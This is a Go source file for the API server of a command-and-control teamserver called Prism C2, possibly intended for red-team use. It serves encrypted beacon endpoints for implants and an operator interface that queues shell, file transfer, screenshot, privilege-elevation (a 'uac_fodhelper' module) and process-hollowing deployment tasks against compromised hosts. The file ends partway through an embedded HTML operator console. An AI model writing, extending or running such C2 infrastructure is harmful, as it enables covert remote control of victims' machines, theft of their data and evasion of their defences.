package api

import (
	"crypto/rand"
	"crypto/subtle"
	"crypto/tls"
	_ "embed"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/gorilla/websocket"
	"github.com/prism-c2/teamserver/internal/agents"
	"github.com/prism-c2/teamserver/internal/crypto"
	"github.com/prism-c2/teamserver/internal/modules"
	"github.com/prism-c2/teamserver/internal/tasks"
	"golang.org/x/crypto/bcrypt"
)

type Server struct {
	addr     string
	certFile string
	keyFile  string
	store    *agents.Store
	queue    *tasks.Queue
	modules  *modules.Store
	// PSK context for the implant's encrypted /api/v1/* endpoints. The
	// operator UI never touches this — the operator authenticates with
	// bearer tokens above, the implant authenticates with the shared
	// PSK at the message layer.
	crypto *crypto.Context

	implantPath string
	operators   map[string][]byte // username -> bcrypt hash
	tokens      map[string]tokenInfo // bearer token -> username + expiry
	tokenMu     sync.RWMutex

	// Single-use WS upgrade tickets. Browser WebSocket APIs cannot set
	// custom headers, so we issue a short-lived HttpOnly cookie after a
	// successful login and have the UI send it on /ws. The bearer token
	// itself never appears in the URL — defeats the previous leak via
	// query-string logging, browser history, and Referer.
	wsTickets map[string]ticketInfo
	ticketMu  sync.Mutex

	upgrader  websocket.Upgrader
	wsClients map[*websocket.Conn]bool
	wsMu      sync.Mutex

	// Login throttle. Previously keyed on username — which let an
	// attacker enumerate operator names by observing the 401/429
	// transition. Now keyed on remote IP, so the throttle is uniform
	// across usernames and enumeration is reduced to timing only.
	loginAttempts map[string][]time.Time
	loginMu       sync.Mutex

	// allowDefaultOp, when true, preserves the legacy "create operator:prism
	// on first run" behaviour. Defaults to false: an empty operators
	// table is a hard error.
	allowDefaultOp bool
}

type tokenInfo struct {
	username  string
	expiresAt time.Time
}

type ticketInfo struct {
	username  string
	expiresAt time.Time
}

const (
	tokenTTL         = 8 * time.Hour
	wsTicketTTL      = 30 * time.Second // single-use, browser WebSocket upgrade
	loginWindow      = time.Minute
	loginMaxAttempts = 10
	wsTicketCookie   = "prism_ws_ticket"
)

func NewServer(addr, certFile, keyFile, implantPath string, store *agents.Store, queue *tasks.Queue, mods *modules.Store, cryptoCtx *crypto.Context, allowDefaultOp bool) *Server {
	s := &Server{
		addr:            addr,
		certFile:        certFile,
		keyFile:         keyFile,
		implantPath:     implantPath,
		store:           store,
		queue:           queue,
		modules:         mods,
		crypto:          cryptoCtx,
		operators:       make(map[string][]byte),
		tokens:          make(map[string]tokenInfo),
		wsTickets:       make(map[string]ticketInfo),
		wsClients:       make(map[*websocket.Conn]bool),
		loginAttempts:   make(map[string][]time.Time),
		allowDefaultOp:  allowDefaultOp,
		upgrader: websocket.Upgrader{
			// Reject cross-origin upgrades — UI is served from the same
			// origin as the API so we never need a permissive CheckOrigin.
			CheckOrigin: func(r *http.Request) bool {
				origin := r.Header.Get("Origin")
				if origin == "" {
					return true
				}
				return sameOrigin(origin, r.Host)
			},
		},
	}

	// Load operators from database
	store.DB().Exec(`CREATE TABLE IF NOT EXISTS operators (username TEXT PRIMARY KEY, password_hash TEXT)`)
	rows, err := store.DB().Query("SELECT username, password_hash FROM operators")
	if err == nil {
		defer rows.Close()
		for rows.Next() {
			var user, hash string
			if rows.Scan(&user, &hash) == nil {
				s.operators[user] = []byte(hash)
			}
		}
	}

	// If no operators in DB, refuse to start unless --allow-default-operator
	// was passed. The old behaviour silently created operator:prism with a
	// well-known password — a hidden default credential that beacons would
	// be answerable by anyone reading the password off a log scrape.
	if len(s.operators) == 0 {
		if !allowDefaultOp {
			log.Fatalf("[!] No operators in database. Run `./prism-server --add-operator user:password` first, or pass --allow-default-operator to auto-create operator:prism (INSECURE).")
		}
		hash, _ := bcrypt.GenerateFromPassword([]byte("prism"), bcrypt.DefaultCost)
		s.operators["operator"] = hash
		store.DB().Exec("INSERT INTO operators (username, password_hash) VALUES (?, ?)",
			"operator", string(hash))
		log.Printf("[!] No operators found — created default operator:prism (change this!)")
	}

	return s
}

// sameOrigin returns true when the Origin header's host matches the request
// Host. We do a literal string compare after stripping the scheme; we don't
// try to enumerate port-vs-no-port cases because the UI is always served
// from the same listener as the WS upgrade.
func sameOrigin(origin, host string) bool {
	// origin looks like "https://host[:port]" or "http://...".
	for i := 0; i < len(origin); i++ {
		if origin[i] == '/' && i+1 < len(origin) && origin[i+1] == '/' {
			origin = origin[i+2:]
			break
		}
	}
	return origin == host
}

func (s *Server) Start() error {
	mux := http.NewServeMux()

	// Implant beacon endpoints — shared PSK auth at the message layer,
	// no HTTP-level auth (matches the old listeners.HTTPS contract so
	// the implant code is unchanged). Routes are registered FIRST so
	// they take precedence over any prefix-matching operator routes.
	mux.HandleFunc("/api/v1/status",   s.implantCheckin)
	mux.HandleFunc("/api/v1/tasks",    s.implantTasks)
	mux.HandleFunc("/api/v1/results",  s.implantResults)
	mux.HandleFunc("/api/v1/modules",  s.implantModules)
	// Operator UI + control plane.
	mux.HandleFunc("/api/auth/login", s.handleLogin)
	mux.HandleFunc("/api/auth/ws-ticket", s.authMiddleware(s.handleWSTicket))
	mux.HandleFunc("/api/agents", s.authMiddleware(s.handleAgents))
	mux.HandleFunc("/api/agents/", s.authMiddleware(s.handleAgentDetail))
	mux.HandleFunc("/api/tasks", s.authMiddleware(s.handleTaskCreate))
	mux.HandleFunc("/api/tasks/", s.authMiddleware(s.handleTaskResult))
	mux.HandleFunc("/api/modules", s.authMiddleware(s.handleModules))
	mux.HandleFunc("/api/modules/upload", s.authMiddleware(s.handleModuleUpload))
	mux.HandleFunc("/api/deploy", s.authMiddleware(s.handleDeploy))
	// WebSocket auth is via a short-lived HttpOnly ticket cookie, NOT the
	// bearer token in the URL. The previous /ws?token=<bearer> design
	// leaked the long-lived bearer into proxy access logs, browser
	// history, DevTools network panels, and any HTTP Referer.
	mux.HandleFunc("/ws", s.wsTicketMiddleware(s.handleWebSocket))

	mux.HandleFunc("/", s.serveUI)

	// Force TLS 1.2 only, disable session resumption, and force HTTP/1.1
	// (no ALPN h2). The default Go TLS config enables TLS 1.3 and
	// session tickets, both of which SChannel (the WinHTTP backend on
	// the implant side) appears to mishandle: the FIRST handshake
	// succeeds, then every retry from the same client process gets a
	// `bad_certificate` alert. Locking to TLS 1.2 + h1.1 + no
	// resumption gives every connection a clean handshake. The cert is
	// still pinned in the implant; this only changes the wire-level
	// TLS flavour.
	tlsCfg := &tls.Config{
		MinVersion:               tls.VersionTLS12,
		MaxVersion:               tls.VersionTLS12,
		SessionTicketsDisabled:   true,
		ClientSessionCache:       nil,
		PreferServerCipherSuites: true,
		NextProtos:               []string{"http/1.1"},
	}
	srv := &http.Server{
		Addr:      s.addr,
		Handler:   mux,
		TLSConfig: tlsCfg,
	}
	return srv.ListenAndServeTLS(s.certFile, s.keyFile)
}

func (s *Server) authMiddleware(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		token := r.Header.Get("Authorization")
		token = strings.TrimPrefix(token, "Bearer ")

		s.tokenMu.RLock()
		info, ok := s.tokens[token]
		s.tokenMu.RUnlock()

		if !ok || time.Now().After(info.expiresAt) {
			if ok {
				s.tokenMu.Lock()
				delete(s.tokens, token)
				s.tokenMu.Unlock()
			}
			http.Error(w, `{"error":"unauthorized"}`, http.StatusUnauthorized)
			return
		}
		next(w, r)
	}
}

// wsTicketMiddleware validates the single-use, short-lived ticket cookie
// issued by /api/auth/ws-ticket and binds the upgraded WebSocket connection
// to the operator username. The bearer token never appears in the URL.
func (s *Server) wsTicketMiddleware(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		cookie, err := r.Cookie(wsTicketCookie)
		if err != nil || cookie.Value == "" {
			http.Error(w, `{"error":"missing ws ticket"}`, http.StatusUnauthorized)
			return
		}
		s.ticketMu.Lock()
		t, ok := s.wsTickets[cookie.Value]
		if ok {
			// Single-use: invalidate immediately on use. This also stops
			// replay from a logged cookie value.
			delete(s.wsTickets, cookie.Value)
		}
		s.ticketMu.Unlock()
		if !ok || time.Now().After(t.expiresAt) {
			http.Error(w, `{"error":"invalid or expired ws ticket"}`, http.StatusUnauthorized)
			return
		}
		// Clear the cookie so the browser stops sending it.
		http.SetCookie(w, &http.Cookie{
			Name:     wsTicketCookie,
			Value:    "",
			Path:     "/ws",
			MaxAge:   -1,
			HttpOnly: true,
			Secure:   true,
			SameSite: http.SameSiteStrictMode,
		})
		next(w, r)
	}
}

// rateLimited returns false if `ip` has exceeded the login attempt cap
// inside the rolling window. Keying on IP (not username) means a probing
// attacker can't enumerate operator names by watching 401-vs-429 — the
// throttle now fires uniformly regardless of whether the username exists.
func (s *Server) rateLimited(ip string) bool {
	s.loginMu.Lock()
	defer s.loginMu.Unlock()
	now := time.Now()
	cutoff := now.Add(-loginWindow)
	attempts := s.loginAttempts[ip]
	// Drop old attempts.
	kept := attempts[:0]
	for _, t := range attempts {
		if t.After(cutoff) {
			kept = append(kept, t)
		}
	}
	if len(kept) >= loginMaxAttempts {
		s.loginAttempts[ip] = kept
		return true
	}
	kept = append(kept, now)
	s.loginAttempts[ip] = kept
	return false
}

func clientIP(r *http.Request) string {
	// X-Forwarded-For is set by reverse proxies. We trust the first hop
	// only when the immediate peer is loopback (the operator typically
	// runs the teamserver behind nginx/Caddy on the same host).
	host, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		host = r.RemoteAddr
	}
	if ip := net.ParseIP(host); ip != nil && ip.IsLoopback() {
		if xff := r.Header.Get("X-Forwarded-For"); xff != "" {
			if comma := strings.IndexByte(xff, ','); comma > 0 {
				return strings.TrimSpace(xff[:comma])
			}
			return strings.TrimSpace(xff)
		}
	}
	return host
}

func (s *Server) handleLogin(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	var req struct {
		Username string `json:"username"`
		Password string `json:"password"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, `{"error":"bad request"}`, http.StatusBadRequest)
		return
	}

	ip := clientIP(r)
	if s.rateLimited(ip) {
		http.Error(w, `{"error":"too many attempts"}`, http.StatusTooManyRequests)
		return
	}

	hash, ok := s.operators[req.Username]
	if !ok || bcrypt.CompareHashAndPassword(hash, []byte(req.Password)) != nil {
		// Constant-time-ish response: same status + body for unknown
		// username and bad password. Combined with the per-IP throttle
		// (not per-username) this prevents username enumeration.
		http.Error(w, `{"error":"invalid credentials"}`, http.StatusUnauthorized)
		return
	}

	tokenBytes := make([]byte, 32)
	if _, err := rand.Read(tokenBytes); err != nil {
		http.Error(w, `{"error":"internal error"}`, http.StatusInternalServerError)
		return
	}
	token := hex.EncodeToString(tokenBytes)

	s.tokenMu.Lock()
	s.tokens[token] = tokenInfo{
		username:  req.Username,
		expiresAt: time.Now().Add(tokenTTL),
	}
	s.tokenMu.Unlock()

	// Successful login clears the attempt counter.
	s.loginMu.Lock()
	delete(s.loginAttempts, ip)
	s.loginMu.Unlock()

	json.NewEncoder(w).Encode(map[string]string{"token": token, "username": req.Username})
}

// handleWSTicket mints a short-lived, single-use ticket cookie the browser
// can present on /ws. The bearer token never crosses the WebSocket URL —
// the cookie is HttpOnly+Secure+SameSite=Strict, scoped to /ws, and expires
// in 30s. Replay after the upgrade fails because the ticket is invalidated
// at first use.
func (s *Server) handleWSTicket(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}
	// Resolve the operator from the bearer token (the same authMiddleware
	// that wraps this handler already validated it; we just want the
	// username to bind the ticket to).
	token := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
	s.tokenMu.RLock()
	info, ok := s.tokens[token]
	s.tokenMu.RUnlock()
	if !ok {
		http.Error(w, `{"error":"unauthorized"}`, http.StatusUnauthorized)
		return
	}

	ticketBytes := make([]byte, 24)
	if _, err := rand.Read(ticketBytes); err != nil {
		http.Error(w, `{"error":"internal error"}`, http.StatusInternalServerError)
		return
	}
	ticket := hex.EncodeToString(ticketBytes)

	s.ticketMu.Lock()
	s.wsTickets[ticket] = ticketInfo{
		username:  info.username,
		expiresAt: time.Now().Add(wsTicketTTL),
	}
	// Opportunistic GC.
	for k, t := range s.wsTickets {
		if time.Now().After(t.expiresAt) {
			delete(s.wsTickets, k)
		}
	}
	s.ticketMu.Unlock()

	http.SetCookie(w, &http.Cookie{
		Name:     wsTicketCookie,
		Value:    ticket,
		Path:     "/ws",
		MaxAge:   int(wsTicketTTL.Seconds()),
		HttpOnly: true,
		Secure:   true,
		SameSite: http.SameSiteStrictMode,
	})
	w.WriteHeader(http.StatusOK)
	_ = subtle.ConstantTimeCompare([]byte{0}, []byte{0}) // touch the secret to discourage DCE
}

func (s *Server) handleAgents(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.store.List())
}

func (s *Server) handleAgentDetail(w http.ResponseWriter, r *http.Request) {
	id := strings.TrimPrefix(r.URL.Path, "/api/agents/")
	parts := strings.SplitN(id, "/", 2)
	agentID := parts[0]

	agent := s.store.Get(agentID)
	if agent == nil {
		http.Error(w, `{"error":"agent not found"}`, http.StatusNotFound)
		return
	}

	if len(parts) == 2 && parts[1] == "tasks" {
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(s.queue.History(agentID))
		return
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(agent)
}

func (s *Server) handleTaskCreate(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	var req struct {
		AgentID  string `json:"agent_id"`
		Type     string `json:"type"`
		Data     string `json:"data"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, `{"error":"bad request"}`, http.StatusBadRequest)
		return
	}

	taskType := parseTaskType(req.Type)
	var data []byte

	switch taskType {
	case tasks.TaskLoadModule, tasks.TaskUnloadModule:
		// Just the module name, no args.
		data = []byte(req.Data)
	case tasks.TaskRunModule, tasks.TaskElevate:
		// The implant's task_run_module expects `<name>\0<args>` — a
		// NUL byte separates the module name from its subcommand args.
		// The WebUI sends "name args..." with a space, so split on the
		// first whitespace and rejoin with a NUL. If there's no space
		// the data is just the module name.
		name := req.Data
		args := ""
		if i := strings.IndexAny(req.Data, " \t"); i >= 0 {
			name = req.Data[:i]
			args = strings.TrimLeft(req.Data[i+1:], " \t")
		}
		data = append([]byte(name), 0)
		if args != "" {
			data = append(data, []byte(args)...)
		}
	case tasks.TaskShell, tasks.TaskDownload, tasks.TaskFileList, tasks.TaskCd:
		data = []byte(req.Data)
	case tasks.TaskSetSleep, tasks.TaskSetJitter, tasks.TaskSwitchTransport:
		val, _ := strconv.Atoi(req.Data)
		data = make([]byte, 4)
		binary.LittleEndian.PutUint32(data, uint32(val))
	case tasks.TaskUpload:
		data = []byte(req.Data)
	case tasks.TaskDeploy:
		// Read implant binary, prepend hollow target name
		implantData, err := os.ReadFile(s.implantPath)
		if err != nil {
			http.Error(w, `{"error":"implant binary not found on server"}`, http.StatusInternalServerError)
			return
		}
		target := req.Data
		if target == "" {
			target = "svchost"
		}
		data = make([]byte, len(target)+1+len(implantData))
		copy(data, target)
		data[len(target)] = 0
		copy(data[len(target)+1:], implantData)
	case tasks.TaskSysinfo, tasks.TaskScreenshot, tasks.TaskPwd, tasks.TaskExit:
		data = nil
	default:
		data = []byte(req.Data)
	}

	task := s.queue.Add(req.AgentID, taskType, data)
	// Panic-safe logging — req.AgentID[:8] on an empty string would crash the
	// teamserver process.
	short := req.AgentID
	if len(short) > 8 {
		short = short[:8]
	}
	log.Printf("[*] Task %d (%s) queued for %s", task.ID, task.TypeName, short)

	s.broadcast(map[string]interface{}{
		"type": "task_created",
		"task": task,
	})

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(task)
}

func (s *Server) handleTaskResult(w http.ResponseWriter, r *http.Request) {
	idStr := strings.TrimPrefix(r.URL.Path, "/api/tasks/")
	id, err := strconv.Atoi(idStr)
	if err != nil {
		http.Error(w, `{"error":"invalid task id"}`, http.StatusBadRequest)
		return
	}

	result := s.queue.GetResult(uint32(id))
	if result == nil {
		http.Error(w, `{"error":"no result yet"}`, http.StatusNotFound)
		return
	}

	// Translate the numeric Result.Status to the same string the Task
	// uses ("completed" / "error") so the UI can match with the same
	// checks it does against the task list.
	statusStr := "completed"
	if result.Status == 1 {
		statusStr = "error"
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{
		"task_id": result.TaskID,
		"status":  statusStr,
		"data":    string(result.Data),
	})
}

func (s *Server) handleModules(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.modules.List())
}

func (s *Server) handleModuleUpload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	name := r.URL.Query().Get("name")
	category := r.URL.Query().Get("category")
	if name == "" || category == "" {
		http.Error(w, `{"error":"name and category required"}`, http.StatusBadRequest)
		return
	}

	data, err := io.ReadAll(io.LimitReader(r.Body, 10*1024*1024))
	if err != nil {
		http.Error(w, `{"error":"read failed"}`, http.StatusBadRequest)
		return
	}

	if err := s.modules.Add(name, category, data); err != nil {
		http.Error(w, fmt.Sprintf(`{"error":"%s"}`, err), http.StatusInternalServerError)
		return
	}

	log.Printf("[*] Module %q uploaded (%s, %d bytes)", name, category, len(data))
	w.WriteHeader(http.StatusCreated)
}

func (s *Server) handleDeploy(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodGet {
		if s.implantPath == "" {
			http.Error(w, `{"error":"no implant configured"}`, http.StatusNotFound)
			return
		}
		info, err := os.Stat(s.implantPath)
		if err != nil {
			http.Error(w, `{"error":"implant not found"}`, http.StatusNotFound)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{
			"path": s.implantPath,
			"size": info.Size(),
		})
		return
	}
	if r.Method == http.MethodPut {
		data, err := io.ReadAll(io.LimitReader(r.Body, 10*1024*1024))
		if err != nil {
			http.Error(w, `{"error":"read failed"}`, http.StatusBadRequest)
			return
		}
		if err := os.WriteFile(s.implantPath, data, 0640); err != nil {
			http.Error(w, fmt.Sprintf(`{"error":"%s"}`, err), http.StatusInternalServerError)
			return
		}
		log.Printf("[*] Implant binary updated (%d bytes)", len(data))
		w.WriteHeader(http.StatusOK)
		return
	}
	http.Error(w, "", http.StatusMethodNotAllowed)
}

func (s *Server) handleWebSocket(w http.ResponseWriter, r *http.Request) {
	conn, err := s.upgrader.Upgrade(w, r, nil)
	if err != nil {
		return
	}

	s.wsMu.Lock()
	s.wsClients[conn] = true
	s.wsMu.Unlock()

	defer func() {
		s.wsMu.Lock()
		delete(s.wsClients, conn)
		s.wsMu.Unlock()
		conn.Close()
	}()

	// Keep connection alive, read pings
	for {
		if _, _, err := conn.ReadMessage(); err != nil {
			break
		}
	}
}

func (s *Server) broadcast(msg interface{}) {
	data, _ := json.Marshal(msg)
	s.wsMu.Lock()
	defer s.wsMu.Unlock()
	for conn := range s.wsClients {
		conn.SetWriteDeadline(time.Now().Add(5 * time.Second))
		if err := conn.WriteMessage(websocket.TextMessage, data); err != nil {
			conn.Close()
			delete(s.wsClients, conn)
		}
	}
}

func (s *Server) serveUI(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	_, _ = w.Write(operatorUIHTML)
}

// ---- Implant beacon endpoints (/api/v1/*) --------------------------------
//
// These used to live in internal/listeners/https.go as a separate HTTPS
// server that competed with this one for the same port. They were merged
// here so a single TLS listener can serve both the implant (no HTTP
// auth, PSK-encrypted bodies) and the operator UI (bearer-token auth,
// JSON) without two net.Listen calls fighting for port 8443.

func (s *Server) implantReadDecrypt(r *http.Request) ([]byte, error) {
	body, err := io.ReadAll(io.LimitReader(r.Body, 4*1024*1024))
	if err != nil {
		return nil, err
	}
	return s.crypto.Decrypt(body)
}

func (s *Server) implantEncryptWrite(w http.ResponseWriter, data []byte) {
	enc, err := s.crypto.Encrypt(data)
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Write(enc)
}

func (s *Server) implantCheckin(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := s.implantReadDecrypt(r)
	if err != nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	agent, err := s.store.Register(data, r.RemoteAddr)
	if err != nil || agent == nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	log.Printf("[+] Agent checkin: %s (%s@%s) from %s", agent.ID, agent.Username, agent.Hostname, agent.ExtIP)
	w.WriteHeader(http.StatusOK)
}

func (s *Server) implantTasks(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := s.implantReadDecrypt(r)
	if err != nil || len(data) < 16 {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	agentID := hex.EncodeToString(data[:16])
	s.store.Touch(agentID)

	serialized := s.queue.Serialize(agentID, data[:16])
	if serialized == nil {
		w.WriteHeader(http.StatusNoContent)
		return
	}

	s.implantEncryptWrite(w, serialized)
}

func (s *Server) implantResults(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := s.implantReadDecrypt(r)
	if err != nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	// RESULT_HEADER: agent_id(16) + task_id(4) + status(4) + data_len(4)
	if len(data) < 28 {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	agentID := hex.EncodeToString(data[:16])
	taskID := binary.LittleEndian.Uint32(data[16:20])
	status := binary.LittleEndian.Uint32(data[20:24])
	dataLen := binary.LittleEndian.Uint32(data[24:28])

	var resultData []byte
	if dataLen > 0 && len(data) >= int(28+dataLen) {
		resultData = data[28 : 28+dataLen]
	}

	result := &tasks.Result{
		TaskID:  taskID,
		AgentID: agentID,
		Status:  status,
		Data:    resultData,
	}
	s.queue.StoreResult(result)

	statusStr := "SUCCESS"
	if status != 0 {
		statusStr = "ERROR"
	}
	log.Printf("[*] Result from %s task=%d status=%s len=%d", agentID[:8], taskID, statusStr, dataLen)

	w.WriteHeader(http.StatusOK)
}

func (s *Server) implantModules(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := s.implantReadDecrypt(r)
	if err != nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	// Implant sends a NUL-terminated C string — trim any trailing NULs
	// before lookup so "uac_fodhelper\x00" doesn't miss "uac_fodhelper".
	modName := strings.TrimRight(string(data), "\x00")
	modData, err := s.modules.Get(modName)
	if err != nil {
		log.Printf("[!] Module request for %q failed: %v", modName, err)
		http.Error(w, "", http.StatusNotFound)
		return
	}

	log.Printf("[*] Serving module %q (%d bytes)", modName, len(modData))
	s.implantEncryptWrite(w, modData)
}

func parseTaskType(s string) uint32 {
	switch strings.ToLower(s) {
	case "shell":
		return tasks.TaskShell
	case "load_module":
		return tasks.TaskLoadModule
	case "run_module":
		return tasks.TaskRunModule
	case "unload_module":
		return tasks.TaskUnloadModule
	case "set_sleep":
		return tasks.TaskSetSleep
	case "set_jitter":
		return tasks.TaskSetJitter
	case "exit":
		return tasks.TaskExit
	case "sysinfo":
		return tasks.TaskSysinfo
	case "switch_transport":
		return tasks.TaskSwitchTransport
	case "elevate":
		return tasks.TaskElevate
	case "upload":
		return tasks.TaskUpload
	case "download":
		return tasks.TaskDownload
	case "screenshot":
		return tasks.TaskScreenshot
	case "file_list":
		return tasks.TaskFileList
	case "pwd":
		return tasks.TaskPwd
	case "cd":
		return tasks.TaskCd
	case "deploy":
		return tasks.TaskDeploy
	default:
		return tasks.TaskNop
	}
}

//go:embed ui/index.html
var operatorUIHTML []byte

const legacyIndexHTML = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Prism C2</title>
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; }
  html, body { height: 100%; overflow: hidden; }
  body { font-family: 'Consolas', 'Courier New', monospace; background: #0a0a0a; color: #00ff88; }
  .header { background: #111; padding: 16px 24px; border-bottom: 1px solid #222; display: flex; justify-content: space-between; align-items: center; flex-shrink: 0; }
  .header h1 { font-size: 20px; color: #00ff88; }
  .header .status { color: #666; font-size: 12px; }
  .container { display: grid; grid-template-columns: 300px 1fr; height: calc(100vh - 53px); min-height: 0; }
  .sidebar { background: #0d0d0d; border-right: 1px solid #222; overflow-y: auto; min-height: 0; }
  .sidebar h2 { padding: 12px 16px; font-size: 13px; color: #666; text-transform: uppercase; letter-spacing: 1px; }
  .agent { padding: 10px 16px; border-bottom: 1px solid #1a1a1a; cursor: pointer; }
  .agent:hover { background: #151515; }
  .agent.active { background: #1a2a1a; border-left: 2px solid #00ff88; }
  .agent .id { font-size: 13px; color: #00ff88; }
  .agent .meta { font-size: 11px; color: #555; margin-top: 4px; }
  .agent .alive { display: inline-block; width: 6px; height: 6px; border-radius: 50%; margin-right: 6px; }
  .agent .alive.yes { background: #00ff88; }
  .agent .alive.no { background: #ff4444; }
  .agent .badge { display: inline-block; font-size: 10px; font-weight: bold; padding: 1px 6px; margin-left: 8px; border-radius: 3px; vertical-align: 1px; }
  .agent .badge.hollow { background: #0a3a1a; color: #00ff88; }
  .agent .badge.direct { background: #3a2a0a; color: #ffaa00; }
  .main { display: flex; flex-direction: column; min-height: 0; }
  .output { flex: 1 1 0; min-height: 0; overflow-y: auto; padding: 16px; font-size: 13px; line-height: 1.6; }
  .output .entry { margin-bottom: 8px; }
  .output .entry .ts { color: #444; }
  .output .entry .task-type { color: #ffaa00; }
  .output .entry .result { color: #ccc; white-space: pre-wrap; word-break: break-all; }
  .output .entry .error { color: #ff4444; }
  .input-bar { display: flex; border-top: 1px solid #222; background: #0d0d0d; }
  .input-bar select { background: #111; color: #00ff88; border: none; border-right: 1px solid #222; padding: 12px; font-family: inherit; }
  .input-bar input { flex: 1; background: transparent; color: #00ff88; border: none; padding: 12px 16px; font-family: inherit; font-size: 14px; outline: none; }
  .input-bar button { background: #00ff88; color: #0a0a0a; border: none; padding: 12px 24px; font-family: inherit; font-weight: bold; cursor: pointer; }
  .login { position: fixed; top: 0; left: 0; right: 0; bottom: 0; background: #0a0a0a; display: flex; align-items: center; justify-content: center; z-index: 100; }
  .login form { background: #111; padding: 32px; border: 1px solid #222; border-radius: 4px; }
  .login input { display: block; width: 250px; margin: 8px 0; padding: 10px; background: #0a0a0a; border: 1px solid #333; color: #00ff88; font-family: inherit; }
  .login button { width: 100%; margin-top: 12px; padding: 10px; background: #00ff88; color: #0a0a0a; border: none; font-family: inherit; font-weight: bold; cursor: pointer; }
</style>
</head>
<body>
<div id="login" class="login">
  <form onsubmit="login(event)">
    <h2 style="color:#00ff88;margin-bottom:16px">PRISM C2</h2>
    <input id="user" placeholder="Username" value="operator">
    <input id="pass" type="password" placeholder="Password">
    <button type="submit">AUTHENTICATE</button>
  </form>
</div>
<div id="app" style="display:none">
  <div class="header">
    <h1>PRISM</h1>
    <span class="status" id="ws-status">disconnected</span>
  </div>
  <div class="container">
    <div class="sidebar">
      <h2>Agents</h2>
      <div id="agent-list"></div>
    </div>
    <div class="main">
      <div class="output" id="output"></div>
      <div class="input-bar">
        <select id="task-type">
          <option value="shell">Shell</option>
          <option value="sysinfo">Sysinfo</option>
          <option value="load_module">Load Module</option>
          <option value="run_module">Run Module</option>
          <option value="unload_module">Unload Module</option>
          <option value="upload">Upload</option>
          <option value="download">Download</option>
          <option value="screenshot">Screenshot</option>
          <option value="file_list">File List</option>
          <option value="pwd">PWD</option>
          <option value="cd">CD</option>
          <option value="set_sleep">Set Sleep</option>
          <option value="set_jitter">Set Jitter</option>
          <option value="elevate">Elevate</option>
          <option value="switch_transport">Switch Transport</option>
          <option value="deploy">Deploy Implant</option>
          <option value="exit">Exit</option>
        </select>
        <input id="task-data" placeholder="Enter command or data..." onkeydown="if(event.key==='Enter')sendTask()">
        <button onclick="sendTask()">SEND</button>
      </div>
    </div>
  </div>
</div>
<script>
let token='', activeAgent='', ws=null;
const api=(path,opts={})=>fetch(path,{...opts,headers:{...opts.headers,'Authorization':'Bearer '+token,'Content-Type':'application/json'},credentials:'same-origin'});

// textContent-safe DOM construction. innerHTML assignments of remote data
// (agent IDs, task results, type names) would let an implant or malicious
// module run script in the operator's browser via reflected output.
function el(tag, attrs, ...children) {
  const n = document.createElement(tag);
  if (attrs) for (const k in attrs) {
    if (k === 'class') n.className = attrs[k];
    else if (k === 'style') n.style.cssText = attrs[k];
    else if (k.startsWith('on') && typeof attrs[k] === 'function') {
      // setAttribute('onclick', fn) would stringify the function and
      // never fire it — event handlers must go through addEventListener.
      n.addEventListener(k.slice(2).toLowerCase(), attrs[k]);
    }
    else n.setAttribute(k, attrs[k]);
  }
  for (const c of children) {
    if (c == null) continue;
    n.appendChild(typeof c === 'string' ? document.createTextNode(c) : c);
  }
  return n;
}

async function login(e){
  e.preventDefault();
  const r=await fetch('/api/auth/login',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:document.getElementById('user').value,password:document.getElementById('pass').value}),credentials:'same-origin'});
  if(!r.ok){alert('Auth failed');return;}
  const d=await r.json();token=d.token;
